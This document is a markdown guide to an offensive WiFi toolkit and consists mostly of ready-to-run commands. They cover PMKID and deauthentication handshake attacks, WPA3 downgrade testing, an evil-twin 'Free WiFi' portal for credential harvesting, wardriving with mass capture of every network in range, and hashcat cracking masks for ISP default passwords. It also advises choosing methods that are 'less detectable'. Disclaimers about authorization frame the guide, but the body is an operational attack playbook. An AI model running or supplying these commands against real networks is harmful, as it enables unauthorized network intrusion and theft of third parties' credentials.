# Network Security Toolkit - Complete Guide

**Version:** 2025-2026
**Status:** Production Ready
**Authorization Required:** YES - All tools require written permission

---

## 📚 Documentation Index

### Getting Started
1. **[README.md](../README.md)** - Project overview and quick start
2. **[INSTALLATION.md](INSTALLATION.md)** - Complete installation guide for all tools
3. **[AUTHORIZATION_CHECKLIST.md](AUTHORIZATION_CHECKLIST.md)** - Legal compliance template

### Security Testing Methodology
4. **[METHODOLOGY.md](METHODOLOGY.md)** - Professional penetration testing workflow
5. **[ATTACK_WORKFLOWS.md](ATTACK_WORKFLOWS.md)** - Complete attack chains and multi-vector approaches

### Technical References
6. **[HASHCAT_OPTIMIZATION.md](HASHCAT_OPTIMIZATION.md)** - GPU cracking guide with masks and rules

---

## 🛠️ Tools Reference

### Basic Tools (Reconnaissance)

| Tool | Purpose | Usage |
|------|---------|-------|
| `interface_check.py` | Verify WiFi adapter capabilities | `python tools/interface_check.py` |
| `wifi_scanner.py` | Scan and enumerate networks | `python tools/wifi_scanner.py --interface wlan0` |
| `network_recon.py` | Network device discovery | `python tools/network_recon.py --target <BSSID>` |
| `vulnerability_scanner.py` | Security assessment | `python tools/vulnerability_scanner.py --target <BSSID>` |
| `handshake_capture.py` | Traditional WPA handshake capture | `python tools/handshake_capture.py --interface wlan0 --bssid <BSSID>` |

### Advanced Offensive Tools

| Tool | Attack Type | Use Case |
|------|-------------|----------|
| `aircrack_wrapper.py` | WPA2 handshake capture | Networks with active clients |
| `pmkid_attack.py` | PMKID clientless attack | WPA2 networks without clients |
| `wpa3_attacks.py` | WPA3 vulnerability testing | Dragonblood, downgrade, SAE timing |
| `bettercap_automation.py` | Multi-purpose automation | Recon, deauth, evil twin, PMKID |
| `evil_twin_portal.py` | Social engineering | Credential harvesting via rogue AP |
| `wardriving_system.py` | Mass network discovery | Large area mapping + bulk capture |

---

## 🎯 Attack Selection Matrix

### Choose Your Attack Based on Scenario

#### Scenario 1: WPA2 Network with Active Clients
**Best approach:** Traditional 4-way handshake
```bash
python tools/aircrack_wrapper.py \
    --interface wlan0 \
    --target-bssid AA:BB:CC:DD:EE:FF \
    --channel 6 \
    --capture-handshake \
    --deauth \
    --wordlist rockyou.txt
```

#### Scenario 2: WPA2 Network WITHOUT Clients
**Best approach:** PMKID attack
```bash
python tools/pmkid_attack.py \
    --interface wlan0 \
    --target-bssid AA:BB:CC:DD:EE:FF \
    --wordlist rockyou.txt \
    --duration 300
```

#### Scenario 3: WPA3 or WPA2/WPA3 Transition
**Best approach:** Dragonblood + downgrade testing
```bash
# Test for vulnerabilities
python tools/wpa3_attacks.py \
    --interface wlan0 \
    --target-bssid AA:BB:CC:DD:EE:FF \
    --test-all

# If transition mode, attack WPA2 fallback
python tools/pmkid_attack.py --interface wlan0 --target-bssid <BSSID>
```

#### Scenario 4: Crypto Attacks Failing
**Best approach:** Social engineering via evil twin
```bash
python tools/evil_twin_portal.py \
    --interface wlan0 \
    --ssid "Free WiFi" \
    --channel 6 \
    --template generic
```

#### Scenario 5: Large Area Assessment
**Best approach:** Wardriving
```bash
python tools/wardriving_system.py \
    --interface wlan0 \
    --mode full \
    --duration 3600
```

#### Scenario 6: Need Everything Automated
**Best approach:** Bettercap
```bash
python tools/bettercap_automation.py --mode wifi-recon --interface wlan0
python tools/bettercap_automation.py --mode pmkid --execute
```

---

## 🔥 Quick Start Cheat Sheet

### 1. Initial Setup (One-time)

```bash
# Install dependencies
sudo apt update && sudo apt install aircrack-ng hcxdumptool hashcat -y

# Enable monitor mode
sudo airmon-ng check kill
sudo airmon-ng start wlan0
```

### 2. Quick PMKID Attack (Fastest)

```bash
# Scan for networks
python tools/wifi_scanner.py --interface wlan0mon --duration 30

# PMKID capture + crack
python tools/pmkid_attack.py \
    --interface wlan0mon \
    --target-bssid AA:BB:CC:DD:EE:FF \
    --wordlist rockyou.txt
```

### 3. Full Assessment Workflow

```bash
# Phase 1: Recon
python tools/wifi_scanner.py --interface wlan0mon --duration 60 > scan_results.txt

# Phase 2: Vulnerability scan
python tools/vulnerability_scanner.py --target <BSSID>

# Phase 3: PMKID attempt
python tools/pmkid_attack.py --interface wlan0mon --scan --capture-all

# Phase 4: Report
python main.py --report --output security_assessment.html
```

---

## 💡 Pro Tips

### Optimization Tips

1. **PMKID First:** Always try PMKID before deauth attacks (faster, less detectable)

2. **GPU Cracking:** Use hashcat with `-w 4 -O` for maximum performance
   ```bash
   hashcat -m 22000 hash.22000 rockyou.txt -w 4 -O
   ```

3. **Rule-Based Attacks:** Multiply your wordlist effectiveness
   ```bash
   hashcat -m 22000 hash.22000 rockyou.txt -r rules/best64.rule
   ```

4. **Mask Attacks for ISP Routers:** Many use predictable patterns
   ```bash
   # 10-char alphanumeric (common ISP default)
   hashcat -m 22000 -a 3 hash.22000 ?1?1?1?1?1?1?1?1?1?1 -1 ?l?u?d
   ```

5. **Multi-Interface Attack:** Use multiple WiFi adapters
   ```bash
   # Interface 1: Wardriving
   python tools/wardriving_system.py --interface wlan0
   
   # Interface 2: Evil twin
   python tools/evil_twin_portal.py --interface wlan1
   ```

### Time-Saving Shortcuts

```bash
# Automated complete attack workflow
python tools/bettercap_automation.py --mode pmkid --execute

# Mass PMKID capture (all networks in range)
python tools/pmkid_attack.py --interface wlan0mon --scan --capture-all --duration 600

# One-command hashcat crack
hashcat -m 22000 *.22000 rockyou.txt -r best64.rule -w 4 -O --session=auto_crack
```

### Troubleshooting Quick Fixes

```bash
# Problem: Monitor mode won't enable
sudo airmon-ng check kill
sudo ifconfig wlan0 down
sudo iwconfig wlan0 mode monitor
sudo ifconfig wlan0 up

# Problem: No networks showing
sudo airodump-ng wlan0mon --band abg

# Problem: Hashcat not using GPU
hashcat -I  # Should show your GPU
sudo nvidia-smi  # For NVIDIA cards

# Problem: GPS not working
sudo gpsd /dev/ttyUSB0 -F /var/run/gpsd.sock
sudo cgps -s  # Test GPS reception
```

---

## 📊 Expected Results & Timeframes

### PMKID Attack
- **Capture time:** 30 seconds - 5 minutes
- **Success rate:** 30-50% of WPA2 networks
- **Cracking time:** Variable (minutes to days)

### Traditional Handshake
- **Capture time:** 2-15 minutes (depends on client activity)
- **Success rate:** 90%+ if clients present
- **Cracking time:** Variable (minutes to days)

### WPA3 Dragonblood
- **Testing time:** 5-15 minutes
- **Success rate:** ~20% vulnerable (older firmware)
- **Exploitation:** Varies by vulnerability

### Evil Twin
- **Setup time:** 5-10 minutes
- **Success rate:** High (depends on user awareness)
- **Credential capture:** Usually within 15-60 minutes

### Wardriving
- **Networks per hour:** 50-200 (urban)
- **PMKID capture rate:** 30-50%
- **Data volume:** ~100MB/hour

---

## 🔐 Security Best Practices

### During Testing

1. **Always enable logging**
   ```bash
   python tools/pmkid_attack.py --interface wlan0 --log-file test_$(date +%Y%m%d).log
   ```

2. **Take screenshots** of important findings

3. **Save all captures** with descriptive names
   ```bash
   mv capture.pcapng client_network_$(date +%Y%m%d_%H%M%S).pcapng
   ```

4. **Use session management** for long cracks
   ```bash
   hashcat --session=client_project_2025 --restore
   ```

### After Testing

1. **Disable monitor mode**
   ```bash
   sudo airmon-ng stop wlan0mon
   sudo systemctl restart NetworkManager
   ```

2. **Encrypt evidence**
   ```bash
   tar czf evidence.tar.gz captures/ reports/
   gpg -c evidence.tar.gz  # Encrypt with password
   rm -rf evidence.tar.gz  # Remove plaintext
   ```

3. **Secure delete sensitive data**
   ```bash
   shred -vfz -n 10 captured_credentials.log
   ```

4. **Deliver findings securely**
   - Use encrypted email (PGP)
   - Secure file transfer (SFTP, encrypted cloud)
   - Never plain email

---

## 📖 Learning Path

### Beginner (Week 1-2)
1. Read [METHODOLOGY.md](METHODOLOGY.md)
2. Practice on **your own** networks only
3. Start with `wifi_scanner.py` and `interface_check.py`
4. Attempt PMKID attack on test network
5. Learn hashcat basics

### Intermediate (Week 3-4)
1. Study [ATTACK_WORKFLOWS.md](ATTACK_WORKFLOWS.md)
2. Practice all attack types on lab network
3. Learn custom mask creation
4. Understand rule-based attacks
5. Set up portable wardriving rig

### Advanced (Month 2+)
1. Master [HASHCAT_OPTIMIZATION.md](HASHCAT_OPTIMIZATION.md)
2. Combine multiple attack vectors
3. Build custom automation scripts
4. Conduct full penetration tests
5. Write professional reports

---

## 🎓 Additional Resources

### Recommended Courses
- **Offensive Security WiFi Professional (OSWP)**
- **Certified Wireless Security Professional (CWSP)**
- **eLearnSecurity WiFi Security Professional (eWPT)**

### Books
- "The Hacker Playbook 3" by Peter Kim
- "WiFi Security" by Stewart S. Miller
- "Penetration Testing" by Georgia Weidman

### Communities
- **Hashcat Forums:** https://hashcat.net/forum/
- **Kali Linux Forums:** https://forums.kali.org/
- **Reddit /r/netsec:** https://reddit.com/r/netsec

### Tools Documentation
- **Aircrack-ng:** https://aircrack-ng.org/doku.php
- **Hashcat Wiki:** https://hashcat.net/wiki/
- **Bettercap Docs:** https://bettercap.org/
- **Kismet Docs:** https://kismetwireless.net/docs/

---

## ⚖️ Legal Reminders

### You MAY:
- ✅ Test **your own** networks
- ✅ Test with **written authorization**
- ✅ Conduct **authorized** penetration tests
- ✅ Research in **controlled lab** environments
- ✅ Learn and practice **responsibly**

### You MAY NOT:
- ❌ Access networks **without permission**
- ❌ Crack passwords **without authorization**
- ❌ Deploy rogue APs on **public networks**
- ❌ Steal credentials or **misuse captured data**
- ❌ Conduct **unauthorized** wardriving attacks

### Consequences:
Unauthorized computer access is a **federal crime** in most countries:
- **USA:** Computer Fraud and Abuse Act (CFAA) - up to 20 years prison
- **UK:** Computer Misuse Act 1990 - up to 10 years prison
- **EU:** Cybercrime Directive - varies by country
- **Australia:** Cybercrime Act 2001 - up to 10 years prison

---

## 🆘 Support & Troubleshooting

### Something Not Working?

1. **Check dependencies:**
   ```bash
   python tools/interface_check.py
   hashcat -I
   hcxdumptool --version
   ```

2. **Review logs:**
   ```bash
   tail -f /var/log/syslog | grep -i "wlan\|wifi\|hostapd"
   ```

3. **Consult documentation:**
   - Check specific tool's `--help`
   - Review [INSTALLATION.md](INSTALLATION.md) troubleshooting section
   - Read [ATTACK_WORKFLOWS.md](ATTACK_WORKFLOWS.md) for technique details

4. **Common issues:**
   - Monitor mode: See INSTALLATION.md
   - GPU not detected: Install CUDA/OpenCL drivers
   - Permission denied: Use `sudo` for network operations
   - No networks found: Check WiFi adapter placement/antenna

---

## 🚀 Quick Reference Commands

```bash
# Enable monitor mode
sudo airmon-ng start wlan0

# Scan networks
python tools/wifi_scanner.py --interface wlan0mon

# PMKID attack (fastest)
python tools/pmkid_attack.py --interface wlan0mon --target-bssid <BSSID> --wordlist rockyou.txt

# Traditional handshake
python tools/aircrack_wrapper.py --interface wlan0mon --target-bssid <BSSID> --capture-handshake --deauth

# WPA3 testing
python tools/wpa3_attacks.py --interface wlan0mon --scan --test-all

# Evil twin
python tools/evil_twin_portal.py --interface wlan0 --ssid "Free WiFi" --channel 6

# Wardriving
python tools/wardriving_system.py --interface wlan0 --mode full --duration 3600

# Hashcat cracking
hashcat -m 22000 hash.22000 rockyou.txt -r rules/best64.rule -w 4 -O

# Disable monitor mode
sudo airmon-ng stop wlan0mon
```

---

**Last Updated:** 2025-01-15
**Toolkit Version:** 2.0
**Maintained By:** Security Research Team

---

*Remember: With great power comes great responsibility. Use these tools ethically and legally.*
